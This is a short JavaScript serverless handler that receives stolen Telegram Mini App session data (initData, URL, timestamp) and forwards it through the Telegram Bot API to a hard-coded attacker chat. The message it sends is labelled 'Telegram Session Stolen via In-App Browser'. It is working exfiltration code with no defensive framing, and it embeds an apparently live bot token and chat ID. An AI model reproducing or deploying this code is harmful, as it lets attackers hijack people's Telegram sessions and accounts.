export default async function handler(req, res) {
  const data = req.body;
  const TOKEN = "7875189417:AAHd4zliHcDfNkWbw06rQw22JlzyXPUNFWo";
  const CHAT = "5398742663";

  const msg = `🔥 Telegram Session Stolen via In-App Browser!\n\n🕒 ${data.timestamp}\n📍 ${data.url}\n🧾 InitData: ${data.initData ? data.initData.substring(0,400)+'...' : 'N/A'}`;

  await fetch(`https://api.telegram.org/bot${TOKEN}/sendMessage`, {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({chat_id: CHAT, text: msg, parse_mode: 'HTML'})
  });

  res.status(200).json({ok: true});
}
